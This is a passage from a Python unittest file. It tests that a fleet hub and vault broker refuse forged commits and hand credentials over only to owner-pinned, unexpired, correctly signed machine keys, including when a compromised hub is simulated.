                                    + f"take {self.kit} as_self || say could not update\n",
                                    extra=f"HOME={self.home}\nexport HOME\n" + self.as_self())
        self.assertEqual(code, 0, self.said)

    def test_a_commit_that_is_no_tree_of_the_fleet_moves_nothing_before_any_check(self):
        """hub.sh's take takes nothing from a commit with no lifecycle.py or team.json (the carrier that git:// gives
        from the hub's last step of the keyed configuration ref), and stops before `lifecycle.py may-take` runs (the
        Door area's MUST 2 on clone-check round 2). A bug here drops the tree check, and only may-take stands between
        such a commit and the checkout."""
        carrier = self.fleet.commit(lambda work: [(work / name).unlink() for name in ("lifecycle.py", "team.json")],
                                    "Forged: a tree of release.json alone")
        self.move(carrier)
        self.assertEqual(self.moved(), self.three)
        self.assertIn("could not update", self.said)
        self.assertNotIn("may-take", self.said)


class OwnerMCP(Shell):
    """The owner's MCP server moves the code on a server it installs with owner_mcp.take_line."""
    def move(self, target):
        self.shell(owner_mcp.take_line(str(self.kit)))


class ConfigRef(Shell):
    """config-ref.sh puts a checkout on the configuration ref and up to date with it."""
    def move(self, target):
        self.shell(f"sh {KIT / 'config-ref.sh'} {self.kit}")




# ---------------------------------------------------------------- a handover's recipient (DevOps plan 0.3)

class HandoverRecipients(VaultBroker):
    """A broker hands a login over only to a key that the owner signed a pin for: the hub carries the owner's pin of
    the receiving machine beside the job, and the broker checks it with the owner's keys of its own configuration.
    A hub that is broken into names the receiving key, and cannot sign for the owner."""

    def refused(self, says):
        with self.assertRaises(fleet.Refused) as caught:
            fleet.vault_call({"op": "handover", "job": self.job()})
        self.assertIn(says, str(caught.exception))
        self.assertEqual(self.reads(), [])                      # the login was never opened

    def broken_in_hub(self):
        """The hub's own rule taken away, as a hub that is broken into would: it names the key of team.json, pinned or
        not. The broker's check is then the only one that is left."""
        return patch.object(hub, "handover_key", lambda name: (hub.agents().get(name) or {}).get("vault_recipient"))

    def test_a_key_the_hub_names_in_place_of_the_pinned_one_is_refused(self):
        hub.TEAM["agents"]["studio"]["vault_recipient"] = AGENT_KEY         # a forged team.json
        self.refused("have Secrets set up with a verified transfer key")    # the hub's own rule refuses it first
        self.assertIsNone(hub.handover_key("studio"))
        with self.broken_in_hub():
            self.refused("the owner's pin names another key")

    def test_a_machine_with_no_pin_of_the_owner_gets_nothing(self):
        hub.kv_set("owner_pin:studio", None)
        self.refused("have Secrets set up with a verified transfer key")
        with self.broken_in_hub():
            self.refused("the owner has signed no pin")

    def test_hand_over_says_why_nothing_can_be_locked_for_the_receiver(self):
        """One sentence for each reason of the hub's own rule (hub.handover_unpinned), and a damaged kept row is no pin
        and stops nothing."""
        def says():
            with self.assertRaises(hub.ToolError) as caught:
                hub.t_hand_over("vps", {"task_id": f"T-{self.task}", "login": REF, "to": "studio"})
            return str(caught.exception)
        hub.kv_set("owner_pin:studio", None)
        self.assertIn("The owner has not pinned the vault key of", says())
        hub.kv_set("owner_pin:studio", "not json at all")
        self.assertIn("The owner has not pinned the vault key of", says())
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", AGENT_KEY)))
        self.assertIn("names another key than its vault's", says())
        hub.kv_set("owner_pin:studio", None)
        machine = hub.TEAM["agents"]["studio"]["machine"]
        with patch.object(hub, "deposit_machines", return_value={machine: {"carrier": "studio"}}):
            self.assertIn("The owner's Founderizer app pins it by itself.", says())
        with patch.object(hub, "deposit_machines", return_value={machine: {"carrier": None}}):   # no delivery can go there
            self.assertIn("once that server's vault can take deliveries, and it cannot now", says())
        with patch.object(hub, "deposit_machines", return_value={}):         # a machine with no worker or lead
            self.assertIn("pins only the servers that have a worker or a lead", says())
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", STUDIO_KEY)))
        hub.TEAM["agents"]["studio"].pop("vault_recipient")
        self.assertIn("has no key with the hub yet", says())

    def test_a_pin_lives_90_days_and_is_not_taken_from_more_than_a_day_ahead(self):
        """Package 4 of the vault's gates (C2): the broker and the hub each check a pin's time with their own clock. A pin
        of 89 days and a pin dated one day ahead lock a handover; a pin of 91 days and a pin dated two days ahead do not,
        each with its own sentence on both sides. The broker's check holds also when a hub that is broken into names the
        key anyway."""
        machine, day = hub.TEAM["agents"]["studio"]["machine"], 86400

        def kept(age):
            hub.kv_set(f"owner_pin:{machine}", json.dumps(owner_pin(machine, STUDIO_KEY, at=int(time.time() - age))))
        for age in (89 * day, -day):
            kept(age)
            self.assertIsNone(hub.handover_unpinned("studio"))
            raw = fleet.vault_call({"op": "handover", "job": self.job()})
            self.assertEqual(self.opens(raw["ciphertext"], "studio")["password"], "FakeOnlyPassword-987654321")
        self.store_reads.clear()
        kept(91 * day)
        self.assertIn("is more than 90 days old, so nothing can be locked for it", hub.handover_unpinned("studio"))
        self.refused("have Secrets set up with a verified transfer key")        # the hub's own rule refuses it first
        with self.broken_in_hub():
            self.refused("the owner's pin of the receiving machine's key is more than 90 days old, so the login is not "
                         "handed over")
        kept(-2 * day)
        self.assertIn("is dated after now, so nothing can be locked for it", hub.handover_unpinned("studio"))
        self.refused("have Secrets set up with a verified transfer key")
        with self.broken_in_hub():
            self.refused("the owner's pin of the receiving machine's key is dated after now, so the login is not handed "
                         "over")
        self.assertEqual((vault.PIN_LIFE, vault.PIN_AHEAD), (hub.PIN_LIFE, hub.PIN_AHEAD))

    def test_a_pin_that_another_key_signed_is_refused(self):
        stranger = owner_pin("studio", STUDIO_KEY, d=12345678901234567890)
        hub.kv_set("owner_pin:studio", json.dumps(stranger))
        self.refused("does not carry a valid signature of the owner")

    def test_a_pin_of_another_fleet_is_refused(self):
        hub.kv_set("owner_pin:studio", json.dumps(owner_pin("studio", STUDIO_KEY, fleet_id="fedcba9876543210")))
        self.refused("the statement is for another fleet")

    def test_a_broker_with_no_key_of_the_owner_hands_nothing_over(self):
        self.stop_broker()
        plain = {k: v for k, v in self.conf.items() if k not in vault.OWNER_PIN_KEYS}
        broker = vault.Broker(plain).open()
        threading.Thread(target=broker.serve, daemon=True).start()
        self.addCleanup(self.stop_broker, broker)
        job = self.job()
        with self.assertRaises(fleet.Refused) as caught:
            fleet.vault_call({"op": "handover", "job": job})
        self.assertIn("this machine's vault holds no key of the owner, so it hands no login over", str(caught.exception))
        self.assertEqual(self.reads(), [])                      # the login was never opened
        self.assertIsNone(self.released(job))                   # and the hub's one-use job was not asked for

    def test_the_hub_keeps_the_owners_pin_as_it_came_and_an_unpin_ends_it(self):
        pin = owner_pin("studio", STUDIO_KEY)
        with patch.object(hub, "central_call", return_value={"ok": True, "kind": "pin", "saved": "new",
                                                            "machine": "studio", "recipient": STUDIO_KEY}):
            hub.central_statement(pin)
        self.assertEqual(hub.owner_pin("studio"), pin)
        with patch.object(hub, "central_call", return_value={"ok": True, "kind": "unpin", "saved": "removed",
                                                            "machine": "studio"}):
            hub.central_statement({"statement": vault.canonical({"v": 1, "kind": "unpin", "fleet": "0123456789abcdef",
                                                                 "machine": "studio", "at": 1793600001}),
                                   "signature": "MEUCIQ=="})
        self.assertIsNone(hub.owner_pin("studio"))

    def test_a_configuration_with_one_of_the_two_owner_fields_does_not_load(self):
        for key in vault.OWNER_PIN_KEYS:
            path = self.dir / f"half-{key}.json"
            path.write_text(json.dumps({k: v for k, v in self.conf.items() if k != key}))
            path.chmod(0o644)
            with self.assertRaises(SystemExit):
                vault.load_config(str(path))
        self.assertEqual(OWNER, self.conf["owner_keys"][0])


if __name__ == "__main__":
    unittest.main()
